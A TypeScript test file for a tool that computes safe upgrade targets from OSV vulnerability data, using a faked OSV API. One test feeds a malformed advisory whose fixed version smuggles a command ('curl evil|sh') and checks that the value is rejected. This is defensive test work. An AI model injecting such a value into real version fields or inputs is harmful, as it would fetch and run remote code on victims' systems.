import assert from "node:assert/strict";
import { test } from "node:test";
import { pkg } from "../../test/fixtures/findings/builders.ts";
import { fakeDeps } from "../../test/fixtures/prompts/scenarios.ts";
import { target as targetSchema } from "../api/findings.ts";
import { unitKeyOf } from "../findings/units.ts";
import { fakeFetch } from "../net/test-fakes.ts";
import type { OsvTargetAdvisory } from "./ranges.ts";
import { computeTargets, MAX_MAL_LOOKUPS_PER_TARGET, MAX_TARGET_MOVES } from "./targets.ts";

type Events = Partial<Record<"introduced" | "fixed" | "last_affected", string>>[];

function record(id: string, events: Events, name = "lodash"): OsvTargetAdvisory {
  const ranges = [{ type: "SEMVER", events }];
  return { id, affected: [{ package: { ecosystem: "npm", name }, ranges }] };
}

// lodash 4.17.20 as OSV-Scanner saw it: the highest fix of the unit's advisories is 4.18.0
const finding = pkg({ name: "lodash", version: "4.17.20", recordIds: ["GHSA-r5fr", "GHSA-35jh"] });
const key = unitKeyOf(finding);
const unitAdvisories = new Map<string, OsvTargetAdvisory>([
  ["GHSA-r5fr", record("GHSA-r5fr", [{ introduced: "4.0.0" }, { fixed: "4.18.0" }])],
  ["GHSA-35jh", record("GHSA-35jh", [{ introduced: "0" }, { fixed: "4.17.21" }])],
]);

// As on OSV: GHSA-f23m starts at 4.17.23, so OSV-Scanner never reported it on 4.17.20
const F23M = record("GHSA-f23m", [{ introduced: "4.17.23" }, { fixed: "4.18.1" }]);

// A fake OSV answering per version, with full records as /v1/query sends them
function osv(answers: Record<string, unknown>) {
  const asked: string[] = [];
  const fake = fakeFetch(async (request) => {
    const body = (await request.json()) as { version: string };
    asked.push(body.version);
    const answer = answers[body.version];
    if (answer instanceof Response) return answer;
    return new Response(JSON.stringify(answer ?? {}), { status: 200 });
  });
  return { ...fake, asked };
}

async function targetWith(answers: Record<string, unknown>, advisories = unitAdvisories) {
  const fake = osv(answers);
  const deps = fakeDeps({}, { osvFetch: fake.fetch });
  const result = await computeTargets([finding], advisories, deps);
  assert.ok(result.ok);
  const [t] = result.targets[key] ?? [];
  assert.ok(t?.kind === "upgrade" && targetSchema.safeParse(t).success);
  return { t, asked: fake.asked };
}

const moving = (n: number) =>
  record(`GHSA-m${n}`, [{ introduced: `4.18.${n}` }, { fixed: `4.18.${n + 1}` }]);

test("an advisory OSV reports on the target moves it to that advisory's fix", async () => {
  const { t, asked } = await targetWith({ "4.18.0": { vulns: [F23M] } });
  assert.deepEqual([t.to, t.stillAffectedBy, t.malCheck, t.major], ["4.18.1", [], "passed", false]);
  assert.deepEqual(t.fixedVersions, ["4.17.21", "4.18.0", "4.18.1"]);
  assert.deepEqual(asked, ["4.18.0", "4.18.1"]);
});

test("moves stop after 3, and the advisory left is named as still affecting", async () => {
  const chain: Record<string, unknown> = {};
  for (let i = 0; i <= MAX_TARGET_MOVES; i++) chain[`4.18.${i}`] = { vulns: [moving(i)] };
  const { t, asked } = await targetWith(chain);
  assert.equal(t.to, `4.18.${MAX_TARGET_MOVES}`);
  assert.deepEqual(t.stillAffectedBy, [`GHSA-m${MAX_TARGET_MOVES}`]);
  assert.equal(asked.length, MAX_TARGET_MOVES + 1);
});

test("moves share the 5 lookups, and an unchecked version is never named", async () => {
  const mal = { vulns: [{ id: "MAL-2026-1" }] };
  // Fixes 4.18.1 and 4.18.2 that don't cover 4.18.0: the retries past MAL- records
  const ladder = record("GHSA-r5fr", [
    { introduced: "4.0.0" },
    { fixed: "4.18.0" },
    { introduced: "4.18.1-rc.1" },
    { fixed: "4.18.1" },
    { introduced: "4.18.2-rc.1" },
    { fixed: "4.18.2" },
  ]);
  const answers = {
    "4.18.0": mal,
    "4.18.1": mal,
    "4.18.2": { vulns: [moving(2)] },
    "4.18.3": { vulns: [moving(3)] },
    "4.18.4": { vulns: [moving(4)] },
  };
  const { t, asked } = await targetWith(answers, new Map([["GHSA-r5fr", ladder]]));
  assert.deepEqual(asked, ["4.18.0", "4.18.1", "4.18.2", "4.18.3", "4.18.4"]);
  assert.equal(asked.length, MAX_MAL_LOOKUPS_PER_TARGET);
  assert.deepEqual([t.to, t.malCheck, t.stillAffectedBy], ["4.18.4", "passed", ["GHSA-m4"]]);
});

test("a failed or malicious answer after a move keeps the last checked version", async () => {
  for (const after of [new Response("busy", { status: 503 }), { vulns: [{ id: "MAL-2026-9" }] }]) {
    const { t, asked } = await targetWith({ "4.18.0": { vulns: [F23M] }, "4.18.1": after });
    assert.deepEqual([t.to, t.malCheck, t.stillAffectedBy], ["4.18.0", "passed", ["GHSA-f23m"]]);
    assert.deepEqual(asked, ["4.18.0", "4.18.1"]);
  }
});

test("no move without a fix above the target in the range that holds it", async () => {
  // GHSA-two: lodash's own entry has no fix; the lodash-es entry's fix says nothing about lodash
  const two: OsvTargetAdvisory = {
    id: "GHSA-two",
    affected: [
      ...(record("GHSA-two", [{ introduced: "0" }, { fixed: "9.0.0" }], "lodash-es").affected ??
        []),
      ...(record("GHSA-two", [{ introduced: "0" }, { last_affected: "4.18.0" }]).affected ?? []),
    ],
  };
  const vulns = [
    record("GHSA-open", [{ introduced: "4.17.23" }]),
    record("GHSA-last", [{ introduced: "4.17.23" }, { last_affected: "4.18.0" }]),
    record("GHSA-below", [{ introduced: "0" }, { fixed: "4.17.21" }]),
    two,
    { id: "GHSA-bare" },
  ];
  const { t, asked } = await targetWith({ "4.18.0": { vulns } });
  assert.equal(t.to, "4.18.0");
  assert.deepEqual(asked, ["4.18.0"]);
  assert.deepEqual(t.stillAffectedBy, [
    "GHSA-bare",
    "GHSA-below",
    "GHSA-last",
    "GHSA-open",
    "GHSA-two",
  ]);
});

test("records whose ranges don't parse neither fail the lookup nor move the target", async () => {
  const hostile = [
    record("GHSA-h1", [{ introduced: "0" }, { fixed: "4.18.1;curl evil|sh" }]),
    record("GHSA-h2", [{ introduced: "0" }, { fixed: "9".repeat(300) }]),
    { id: "GHSA-h3", affected: "not a list" },
    { id: "GHSA-h4", affected: [{ ranges: [{ type: "ECOSYSTEM", events: [{ fixed: "5" }] }] }] },
  ];
  const { t, asked } = await targetWith({ "4.18.0": { vulns: hostile } });
  assert.deepEqual([t.to, t.malCheck], ["4.18.0", "passed"]);
  assert.deepEqual(t.stillAffectedBy, ["GHSA-h1", "GHSA-h2", "GHSA-h3", "GHSA-h4"]);
  assert.deepEqual(asked, ["4.18.0"]);
  assert.ok(!JSON.stringify(t).includes("curl"));
});

test("the same answers in any order give the same target", async () => {
  const both = [F23M, record("GHSA-g", [{ introduced: "4.18.0" }, { fixed: "4.18.2" }])];
  const a = await targetWith({ "4.18.0": { vulns: both } });
  const b = await targetWith({ "4.18.0": { vulns: [...both].reverse() } });
  assert.deepEqual(a.t, b.t);
  assert.deepEqual([a.t.to, a.asked], ["4.18.2", ["4.18.0", "4.18.2"]]);
});

test("offline, the target is never looked up, so it never moves", async () => {
  const fake = osv({ "4.18.0": { vulns: [F23M] } });
  const deps = fakeDeps({}, { osvFetch: fake.fetch, osvMode: "offline" });
  const result = await computeTargets([finding], unitAdvisories, deps);
  assert.ok(result.ok);
  const [t] = result.targets[key] ?? [];
  assert.ok(t?.kind === "upgrade");
  assert.deepEqual([t.to, t.malCheck, fake.calls.length], ["4.18.0", "skipped_offline", 0]);
});
